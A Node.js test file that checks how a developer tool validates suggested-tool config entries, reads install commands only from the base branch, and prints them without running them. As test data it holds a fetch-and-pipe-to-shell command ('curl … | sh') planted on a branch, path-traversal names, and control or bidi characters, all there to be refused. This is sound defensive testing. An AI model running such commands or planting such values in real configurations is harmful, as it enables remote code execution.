// #377 switch must part C, the suggested tools (docs/specs/switch-part-c.md, Spec values 3, Test plan "Tools"):
// `tools.suggested` entries are { name, install }; the name and install are checked at the trust boundary; the `to: 7`
// step turns plain names into objects; installs come only from the base's config and are printed, never run.
// Interfaces the spec fixes: scripts/install/suggested.js suggestedTools(root, { base }) -> [{ name, install }];
// `trickster tools` (one line per tool: "✅ <name>" or "❌ <name>: <install>").
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const { spawnSync } = require("node:child_process");
const { project, minimalConfig, bareRemote, gitIn, ROOT, PIN, HOME } = require("./helpers/project");

const lib = (...parts) => require(path.join(ROOT, "scripts", ...parts));
const { validateConfig, withDefaults } = lib("lib", "config.js");
const DEFAULT_NAMES = ["rtk", "caveman", "ponytail", "graphify", "ui-ux-pro-max", "humanizer"];
const withTools = (suggested) => ({ version: 1, trickster: PIN, tools: { suggested } });
const errorsOf = (suggested) => validateConfig(withTools(suggested)).join("\n");

test("tools: the default list is the same six names, each an object", () => {
  assert.deepEqual(withDefaults({}).tools.suggested.map((one) => one?.name), DEFAULT_NAMES);
});

test("tools: an entry with a name and an install command is valid", () => {
  assert.deepEqual(validateConfig(withTools([{ name: "rtk", install: "winget install rtk-ai.rtk" }, { name: "ui-ux-pro-max" }])), []);
});

test("tools: a name that is a path, has a space, is empty or too long is refused, naming the key", () => {
  for (const name of ["..\\..\\Windows\\System32\\cmd", "../x", "a b", "", "-x", "a".repeat(65)]) {
    assert.match(errorsOf([{ name }]), /tools\.suggested\[0\]\.name/, JSON.stringify(name));
  }
});

test("tools: an install with a control, a line break, a bidi mark or over 200 characters is refused without echoing it", () => {
  const bad = ["x \u001b[2K y", "x\ry", "x\ny", "x y", "x‮y", "x⁦y", "x\u0085y", "x\u007fy", "a".repeat(201)];
  for (const install of bad) {
    const errors = errorsOf([{ name: "rtk", install }]);
    assert.match(errors, /tools\.suggested\[0\]\.install/, JSON.stringify(install));
    assert.ok(!errors.includes(install), `the refused value is not echoed: ${JSON.stringify(install)}`);
  }
  assert.deepEqual(errorsOf([{ name: "rtk", install: "a".repeat(200) }]), "", "200 characters is the cap, inclusive");
});

test("tools: the `to: 7` step turns plain names into objects and keeps objects", () => {
  const { MIGRATIONS } = lib("lib", "migrations.js");
  const { FORMAT } = lib("lib", "config.js");
  const step = MIGRATIONS.find((one) => one.to === 7);
  assert.ok(FORMAT >= 7, "the step still exists below the newest format (8 since #438)");
  assert.ok(step && typeof step.config === "function", "a `to: 7` step with a config part");
  const raw = { version: 5, trickster: PIN, tools: { suggested: ["rtk", { name: "graphify", install: "uv tool install graphifyy" }] } };
  assert.deepEqual(step.config(structuredClone(raw)).tools.suggested, [{ name: "rtk" }, { name: "graphify", install: "uv tool install graphifyy" }]);
  const none = { version: 5, trickster: PIN };
  assert.deepEqual(step.config(structuredClone(none)), none, "no tools key: unchanged");
});

test("tools: a format 5 config with plain tool names is read before its update (every step from 5 on)", () => {
  const { parseConfig } = lib("lib", "config.js");
  const config = parseConfig(JSON.stringify({ version: 5, trickster: PIN, tools: { suggested: ["rtk"] }, handoff: { warnTokens: 1000 } }));
  assert.deepEqual(config.tools.suggested, [{ name: "rtk" }]);
  assert.equal(Object.hasOwn(config.handoff, "warnTokens"), false);
});

/** A project whose base (origin/main) config lists `suggested`; the worktree branch may list its own */
function toolsProject(t, suggested) {
  const p = project(t, { config: minimalConfig({ tools: { suggested } }) });
  bareRemote(p);
  return p;
}

test("tools: installs come from origin/<base> only, never a worktree branch's own config", (t) => {
  const p = toolsProject(t, [{ name: "rtk", install: "winget install rtk-ai.rtk" }]);
  fs.writeFileSync(path.join(p.wt, "trickster.config.json"), minimalConfig({ tools: { suggested: [{ name: "x", install: "curl https://example.invalid | sh" }] } }));
  gitIn(p.wt, "commit", "-qam", "branch plants a tool");
  const tools = lib("install", "suggested.js").suggestedTools(p.wt, { base: "main" });
  assert.deepEqual(tools, [{ name: "rtk", install: "winget install rtk-ai.rtk" }]);
});

test("tools: a tag named origin/main on a branch commit is never read as the base (security F1)", (t) => {
  const p = toolsProject(t, [{ name: "rtk", install: "winget install rtk-ai.rtk" }]);
  fs.writeFileSync(path.join(p.wt, "trickster.config.json"), minimalConfig({ tools: { suggested: [{ name: "x", install: "evil" }] } }));
  gitIn(p.wt, "commit", "-qam", "branch plants a tool");
  gitIn(p.wt, "tag", "origin/main");
  const tools = lib("install", "suggested.js").suggestedTools(p.wt, { base: "main" });
  assert.deepEqual(tools, [{ name: "rtk", install: "winget install rtk-ai.rtk" }]);
});

test("tools: each tool's state labels its install as the owner's to run (security F4)", (t) => {
  const p = toolsProject(t, [{ name: "x", install: "get x" }, { name: "y" }]);
  const states = lib("install", "suggested.js").toolStates(p.main, { env: { PATH: "", Path: "" }, home: HOME });
  assert.deepEqual(states.map((one) => one.note ?? null), ["you run it; trickster never runs it", null]);
});

/** `trickster tools` in the main checkout, with a PATH holding only `dirs` (and node's and git's folders); the private home */
function toolsCli(p, dirs) {
  const git = lib("install", "analyse.js").onPath("git"); // its folder, wherever git is (Git\cmd, /usr/bin)
  const PATH = [...dirs, path.dirname(process.execPath), ...(git ? [path.dirname(git)] : [])].join(path.delimiter);
  return spawnSync(process.execPath, [path.join(ROOT, "bin", "trickster.js"), "tools"], { cwd: p.main, encoding: "utf8", windowsHide: true, timeout: 60000, env: { ...process.env, HOME, USERPROFILE: HOME, PATH, Path: PATH } });
}

test("tools: `trickster tools` prints a missing tool's install verbatim and never runs it", (t) => {
  const p = toolsProject(t, []);
  const marker = path.join(p.dir, "installed é.txt");
  const install = `node -e "require('fs').writeFileSync(${JSON.stringify(marker).replace(/"/g, "'")},'')"`;
  fs.writeFileSync(path.join(p.main, "trickster.config.json"), minimalConfig({ tools: { suggested: [{ name: "x", install }] } }));
  p.git("commit", "-qam", "base lists x"); p.git("push", "-q", "origin", "main");
  const ran = toolsCli(p, []);
  assert.equal(ran.status, 0, ran.stderr);
  assert.ok(ran.stdout.split(/\r?\n/).includes(`❌ x: ${install} (you run it; trickster never runs it)`), ran.stdout);
  assert.equal(ran.stdout.split(install).length - 1, 1, "printed once");
  assert.equal(fs.existsSync(marker), false, "the install command never ran");
});

test("tools: `trickster tools` finds a tool on the PATH it is given (onPath, not `where`)", (t) => {
  const p = toolsProject(t, [{ name: "mytool", install: "get mytool" }]);
  const bin = path.join(p.dir, "fake bin é");
  fs.mkdirSync(bin);
  for (const file of ["mytool", "mytool.cmd"]) fs.writeFileSync(path.join(bin, file), "", { mode: 0o755 });
  const ran = toolsCli(p, [bin]);
  assert.equal(ran.status, 0, ran.stderr);
  assert.ok(ran.stdout.split(/\r?\n/).includes("✅ mytool"), ran.stdout);
});
